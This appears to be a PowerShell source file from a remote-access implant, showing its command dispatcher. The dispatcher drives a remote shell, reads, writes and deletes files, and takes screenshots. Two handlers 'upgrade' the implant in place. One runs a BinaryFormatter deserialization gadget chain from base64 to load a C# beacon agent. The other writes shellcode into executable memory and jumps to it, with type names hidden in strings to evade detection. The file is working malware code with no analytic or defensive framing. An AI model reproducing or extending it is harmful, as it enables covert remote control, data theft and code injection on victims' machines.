    # ── 80-dispatch.ps1 ─ command dispatch and the two re-arm arms ────────────────
    $script:corrId = 0
    $script:exiting = $false
    $script:injectEntry = [IntPtr]::Zero
    # A reply without its correlation id yet - the dispatch splices the id in.
    function Bare([uint32]$status) { return ,(U32Bytes $status) }

    # ── 0x0B ExploitInsecureDeserialization ───────────────────────────────────────
    # Re-arm in place with the C# HTTP-beacon agent: the command carries `!d=` (0 = the
    # plain formatter, 1 = the script-driven delegate chain), `!e=` (the entry class of
    # the drive), NAME=value lines to set first (H_URL with the target's identity
    # segment), a blank line, then `stage1B64\nblobB64`. Returns the reply status.
    function B64Stream($base64) {
        # [string] cast at the binder boundary: the variable may be PSObject-wrapped
        $raw = CallStatic (ResolveM 'System.Convert') 'FromBase64String' @([string]$base64)
        # Ctor-seeded stream - NO Write, NO Position set: a fresh buffer-backed stream is
        # already at Position 0, and New-Object's own binder takes the [byte[]] argument.
        return (New-Object 'IO.MemoryStream' (,[byte[]]$raw))
    }
    # The reflection-wrapped formatter chain, byte for byte the proven one: every
    # sensitive type and method name rides in a string literal. All .NET 2.0 reflection.
    function Invoke-UpgradeNet([byte[]]$p) {
        try {
            # The payload is latin-1 text (the JScript agent's charCodeAt&255 semantics)
            $payloadText = '' + @(CallInst (CallStatic $utf8 'GetEncoding' @(28591)) 'GetString' (,[byte[]]$p))[0]
            $headerEnd = $payloadText.IndexOf("`n`n")
            $headerLines = @()
            $bodyText = ''
            if ($headerEnd -ge 0) {
                $headerLines = $payloadText.Substring(0, $headerEnd) -split "`n"
                $bodyText = $payloadText.Substring($headerEnd + 2)
            }
            $stage1Split = $bodyText.IndexOf("`n")
            $stage1B64 = ''
            $blobB64 = ''
            if ($stage1Split -ge 0) {
                $stage1B64 = ($bodyText.Substring(0, $stage1Split) -replace '\s', '')
                $blobB64 = ($bodyText.Substring($stage1Split + 1) -replace '\s', '')
            }
            # the CLR the successor must load is pinned before its variables are set
            try { Set-Item -Path 'env:COMPLUS_Version' -Value $script:clrVersion } catch {}
            $driveMode = 0
            $entryPoint = ''
            foreach ($line in $headerLines) {
                $l = $line.TrimEnd("`r")
                if ($l.Length -eq 0) { continue }
                if ($l.StartsWith('!d=')) {
                    $driveMode = 0
                    try { $driveMode = [int]$l.Substring(3) } catch {}
                } elseif ($l.StartsWith('!e=')) {
                    $entryPoint = $l.Substring(3)
                } else {
                    $eq = $l.IndexOf('=')
                    if ($eq -gt 0) { try { Set-Item -Path ('env:' + $l.Substring(0, $eq)) -Value $l.Substring($eq + 1) } catch {} }
                }
            }
            # ResolveM returns comma-wrapped (PSObject-wrapped on PS 2.0): unwrapped and
            # [Type]-cast ONCE here; every later use is raw.
            $fmtType = [Type](@(ResolveM 'System.Runtime.Serialization.Formatters.Binary.BinaryFormatter')[0])
            # TWO public overloads (Stream / Stream+HeaderHandler): pin the signature.
            $deserialize = $fmtType.GetMethod('Deserialize', [Type[]]@([IO.Stream]))
            if ($stage1B64.Length -gt 0) {
                # [IO.Stream] cast: PS wraps the helper's return in PSObject, and
                # reflection Invoke does NOT unwrap it the way direct method calls do.
                try { $null = $deserialize.Invoke((CallStatic (ResolveM 'System.Activator') 'CreateInstance' @($fmtType)), @([IO.Stream](B64Stream $stage1B64))) } catch { }
            }
            $fmt = CallStatic (ResolveM 'System.Activator') 'CreateInstance' @($fmtType)
            if ($driveMode -eq 1) {
                # A one-element ArrayList holding undefined marshals to a null argument;
                # here a single-element object[] with $null.
                $delegate = $deserialize.Invoke($fmt, @([IO.Stream](B64Stream $blobB64)))
                $asm = $delegate.GetType().GetMethod('DynamicInvoke').Invoke($delegate, [object[]]@(,[object[]]@($null)))
                $null = $asm.GetType().GetMethod('CreateInstance', [Type[]]@([string])).Invoke($asm, @([string]$entryPoint))
            } else {
                $null = $deserialize.Invoke($fmt, @([IO.Stream](B64Stream $blobB64)))
            }
            # Reaching this line means the chain returned; the successor may equally have
            # taken this thread for good, in which case nothing after it ever runs.
            return 0
        } catch {
            Dbg '[0x0B] failed' $_.Exception.Message #dbg
            return 1
        }
    }

    # ── 0x0C UpgradeNative ────────────────────────────────────────────────────────
    # Re-arm in place with the PIC WebSocket agent: the command carries
    # [binLen u32le][PIC][NAME=value lines] (W_URL is the variable the injected agent
    # reads). Returns 0 once the payload is staged - the caller answers FIRST, then hands
    # this thread over (Invoke-InjectEntry); 1 when nothing was staged.
    function Invoke-UpgradeNative([byte[]]$p) {
        if ($p.Length -lt 5) { return 1 }
        $binLen = [int](RdU32 $p 0)
        if ($binLen -le 0 -or $binLen -gt ($p.Length - 4)) { return 1 }
        $start = 4 + $binLen
        while ($start -lt $p.Length) {
            $nl = -1
            $i = $start
            while ($i -lt $p.Length) { if ($p[$i] -eq 10) { $nl = $i; break }; $i++ }
            $end = $p.Length
            if ($nl -ge 0) { $end = $nl }
            $line = (S8 (Slice $p $start ($end - $start))).TrimEnd([char[]]@([char]13))
            $eq = $line.IndexOf('=')
            if ($eq -gt 0) { try { Set-Item -Path ('env:' + $line.Substring(0, $eq)) -Value $line.Substring(($eq + 1)) } catch { return 1 } }
            if ($nl -lt 0) { break }
            $start = $nl + 1
        }
        # commit + reserve, PAGE_EXECUTE_READWRITE
        $pic = Slice $p 4 $binLen
        $base = New-Object 'byte[]' $ptrSize
        $sz = New-Object 'byte[]' $ptrSize
        CopyBytes (U64Bytes ([uint64]$pic.Length)) 0 $sz 0 $ptrSize
        $st = [int](Nc $K.avm @([IntPtr](-1), [byte[]]$base, [IntPtr]::Zero, [byte[]]$sz, [uint32]12288, [uint32]64))
        if ($st -lt 0) { return 1 }
        $mem = (RdPtr $base 0)
        MemWrBytes $mem 0 $pic
        # The injector's parameter block, where the C# agent puts it - the TEB's unused
        # ActiveRpcHandle slot (+0x50 x64, +0x28 x86):
        #   { InjectorVersion = 0xFFFFFFFF, InjectorCompilationType = 100, DllPath = NULL }
        $prm = MemAlloc (2 * $ptrSize)
        MemWrU32 $prm 0 ([uint32]4294967295)
        MemWr32 $prm 4 100
        MemWrPtr $script:teb (Off-Peb 80 40) $prm
        $script:injectEntry = $mem
        return 0
    }
    # The hand-off: the C# agent's EntryDelegate shape - int entry(ulong injectorVersion).
    # From here this thread belongs to the PIC agent; while it lives the call never
    # returns. If it does return, the injected agent bailed out and this process simply
    # goes on being the PowerShell agent.
    function Invoke-InjectEntry([IntPtr]$mem) {
        $d = BindPtr $mem 'i|U'
        $null = Nc $d @([uint64]4294967295)
    }

    # ── the dispatch ──────────────────────────────────────────────────────────────
    # A command frame [opcode][corrId u32le][payload] → its reply [status][corrId][body],
    # the id echoed after the status (0 = unmatched). Every handler answers BARE -
    # [status][body] - and the id is spliced in here, once. A handler that throws answers
    # status 1: one bad command never costs the session.
    function DispatchCommand([byte[]]$frame) {
        $script:corrId = 0
        if ($frame.Length -ge 5) { $script:corrId = RdU32 $frame 1 }
        $op = [int]$frame[0]
        $n = $frame.Length - 5
        if ($n -lt 0) { $n = 0 }
        $script:injectEntry = [IntPtr]::Zero
        $r = $null
        try {
            if ($op -eq 1) { $r = Shell-Open }
            elseif ($op -eq 2 -or $op -eq 3 -or $op -eq 4) {
                if ($n -lt 8) { $r = Bare 1 }
                else {
                    $sid = RdU64 $frame 5
                    if ($op -eq 2) { $r = Shell-Write $sid $frame 13 ($n - 8) }
                    elseif ($op -eq 3) { $r = Shell-Read $sid }
                    else { $r = Shell-Close $sid }
                }
            }
            elseif ($op -eq 5) {
                # the request's block is validated first: a request without one, or with too
                # few bytes for the one it names, is malformed - never a path error
                $req = Fs-ParseListRequest $frame 5
                if ($null -eq $req) { $r = Fs-Fail 66 0 }
                else {
                    # the path as sent, '' for the roots (the panel lists them as the empty path)
                    $path = Wire-Path $frame 5
                    if ($path -eq $null) { $r = Fs-Fail 59 0 } else { $r = Fs-List $path $req }
                }
            }
            elseif ($op -eq 6) { $r = Fs-Read (Slice $frame 5 $n) }
            elseif ($op -eq 7) { $r = Fs-Hash (Slice $frame 5 $n) }
            elseif ($op -eq 13) { $r = Fs-Write (Slice $frame 5 $n) }
            elseif ($op -eq 14) { $r = Fs-Mkdir (Slice $frame 5 $n) }
            elseif ($op -eq 15) { $r = Fs-Rmdir (Slice $frame 5 $n) }
            elseif ($op -eq 16) { $r = Fs-Rmfile (Slice $frame 5 $n) }
            elseif ($op -eq 8) { $r = Screen-ListDisplays }
            elseif ($op -eq 9) { $r = Screen-Shot (Slice $frame 5 $n) }
            elseif ($op -eq 10) { $script:exiting = $true; $r = Bare 0 }
            elseif ($op -eq 11) { $r = Bare (Invoke-UpgradeNet (Slice $frame 5 $n)) }
            elseif ($op -eq 12) { $r = Bare (Invoke-UpgradeNative (Slice $frame 5 $n)) }
            else { $r = Bare 2 }
        } catch {
            Dbg '[cmd] handler threw' $_.Exception.Message #dbg
            $script:injectEntry = [IntPtr]::Zero
            $r = Bare 1
        }
        if ($r -eq $null -or $r.Length -lt 4) { $r = Bare 1 }
        # [status][body] → [status][corrId][body]
        $reply = New-Object 'System.Collections.ArrayList'
        $null = $reply.Add((Slice $r 0 4))
        $null = $reply.Add((U32Bytes $script:corrId))
        if ($r.Length -gt 4) { $null = $reply.Add((Slice $r 4 ($r.Length - 4))) }
        return ,(Join-Bytes $reply)
    }
